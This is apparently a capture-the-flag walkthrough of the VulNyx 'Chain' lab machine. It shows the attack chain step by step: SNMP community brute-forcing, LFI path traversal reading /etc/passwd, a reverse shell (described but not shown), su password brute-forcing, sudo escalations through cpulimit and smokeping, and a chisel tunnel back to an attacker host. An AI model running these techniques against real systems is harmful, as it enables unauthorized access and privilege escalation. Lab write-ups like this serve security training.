---
date: 2025-02-06T22:12:01+08:00
title : 'Vulnyx-Chain'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sVC -O 192.168.1.120 -p 80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.56 ((Debian))
|_http-title: Chain
|_http-server-header: Apache/2.4.56 (Debian)
MAC Address: 08:00:27:F1:7C:E9 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, Linux 5.0 - 5.14, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop

$ nmap -sU --top-ports 25 192.168.1.120 -o nmapscan/nmap_udp
...
161/udp   open          snmp
...

$ curl http://192.168.1.120/index.html
<!DOCTYPE html>
<html>
  <head>
    <title>Chain</title>
  </head>
  <body>
    <h1>Chain</h1>
    <p>Don't worry bro, the chain will show you the way...</p>
    <img src="chain.png">
  </body>
</html>

$ gobuster dir -u http://192.168.1.120/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,php,txt,zip
/index.html           (Status: 200) [Size: 202]
/wordpress            (Status: 301) [Size: 318] [--> http://192.168.1.120/wordpress/]
/javascript           (Status: 301) [Size: 319] [--> http://192.168.1.120/javascript/]

$ binwalk chain.png

DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             JPEG image data, JFIF standard 1.01
42205         0xA4DD          PEM RSA private key

$ strings chain.png
...
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: DES-EDE3-CBC,92E78A581F3E1F25
pLzUnqFfRfhNyMnFWUQJj0+h6ctKAR0G83+8TCL7X8H571/20pdIDmQtLVut5Che
...
qd+4B2iD0e5kBvUxmiNmTiC+9xP1oi5Z2PR28bcGy7JWj3yQ8ra4YKP1PLbmY1yq
MwqyWhIV0Hv1iSp8iEXWwRX/BuQH5nbHWgkzykGQkEp8c2M2op0CaA==
-----END RSA PRIVATE KEY-----
```

将这个密钥保存到本地 id_rsa

```text
$ msfconsole
msf6 > use auxiliary/scanner/snmp/snmp_login
msf6 auxiliary(scanner/snmp/snmp_login) > set rhosts 192.168.1.120
msf6 auxiliary(scanner/snmp/snmp_login) > exploit
[!] No active DB -- Credential data will not be saved!
[+] 192.168.1.120:161 - Login Successful: security (Access level: read-only); Proof (sysDescr.0): Linux chain 5.10.0-23-amd64 #1 SMP Debian 5.10.179-1 (2023-05-12) x86_64
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed

$ snmpwalk 192.168.1.120 -v 2c -c security
iso.3.6.1.2.1.1.1.0 = STRING: "Linux chain 5.10.0-23-amd64 #1 SMP Debian 5.10.179-1 (2023-05-12) x86_64"
iso.3.6.1.2.1.1.2.0 = OID: iso.3.6.1.4.1.8072.3.2.10
iso.3.6.1.2.1.1.3.0 = Timeticks: (234464) 0:39:04.64
iso.3.6.1.2.1.1.4.0 = STRING: "Blue <blue@chaincorp.nyx>"
iso.3.6.1.2.1.1.5.0 = STRING: "Chain"
iso.3.6.1.2.1.1.6.0 = STRING: "VulNyx.com"
iso.3.6.1.2.1.1.8.0 = Timeticks: (5) 0:00:00.05
iso.3.6.1.2.1.1.9.1.2.1 = OID: iso.3.6.1.6.3.10.3.1.1
...

$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
192.168.1.120   chaincorp.nyx

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters

$ wfuzz -c --hh 202 -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://chaincorp.nyx/ -H "Host:FUZZ.chaincorp.nyx"
000009532:   400        10 L     35 W       301 Ch      "#www"
000010581:   400        10 L     35 W       301 Ch      "#mail"
000012080:   200        20 L     37 W       628 Ch      "utils"

$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
192.168.1.120   chaincorp.nyx utils.chaincorp.nyx

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
```

可以观察到实际上是一个参数来执行的 php

```text
$ curl http://utils.chaincorp.nyx/include.php?in=../../../../../etc/passwd
<pre>
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:109::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:104:110:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
blue:x:1000:1000:blue:/home/blue:/bin/bash
red:x:1001:1001:red:/home/red:/bin/bash
Debian-snmp:x:106:113::/var/lib/snmp:/bin/false
Debian-exim:x:107:114::/var/spool/exim4:/usr/sbin/nologin
smokeping:x:108:115:SmokePing daemon,,,:/var/lib/smokeping:/usr/sbin/nologin
</pre>
```

我们直接丢一个 php-chains 的反弹 shell

成功反弹

```text
www-data@chain:/tmp$ ./suForce -u blue -w techyou.txt
skyblue

www-data@chain:/tmp$ su blue
Password:skyblue

blue@chain:~$ cat user.txt
eb46e37ab06e8c080be2b907036b8205

blue@chain:~$ sudo -l
Matching Defaults entries for blue on chain:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User blue may run the following commands on chain:
    (red) NOPASSWD: /usr/bin/cpulimit

blue@chain:~$ sudo -u red cpulimit -l 100 -f /bin/sh

Process 20507 detected
$ bash
red@chain:/home/blue$ id
uid=1001(red) gid=1001(red) grupos=1001(red)
red@chain:/home/blue$ sudo -l
Matching Defaults entries for red on chain:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User red may run the following commands on chain:
    (root) NOPASSWD: /usr/sbin/smokeping

red@chain:/home/blue$ sudo /usr/sbin/smokeping --man
!sh
# bash
root@chain:/home/blue# id
uid=0(root) gid=0(root) grupos=0(root)

root@chain:~# cat root.txt
e3ed9239f6a751276f3e803968efb36b
```

---

```text
Problem:
www-data@chain:/tmp$ ss -tunlp
Netid  State   Recv-Q  Send-Q   Local Address:Port   Peer Address:Port Process
udp    UNCONN  0       0              0.0.0.0:161         0.0.0.0:*
udp    UNCONN  0       0              0.0.0.0:68          0.0.0.0:*
tcp    LISTEN  0       128          127.0.0.1:22          0.0.0.0:*
tcp    LISTEN  0       20           127.0.0.1:25          0.0.0.0:*
tcp    LISTEN  0       511                  *:80                *:*
tcp    LISTEN  0       20               [::1]:25             [::]:*

www-data@chain:/tmp$ ssh -i id_rsa red@localhost
Load key "id_rsa": error in libcrypto
red@localhost: Permission denied (publickey).

./chisel client 192.168.1.32:4321 R:8888:127.0.0.1:22
```
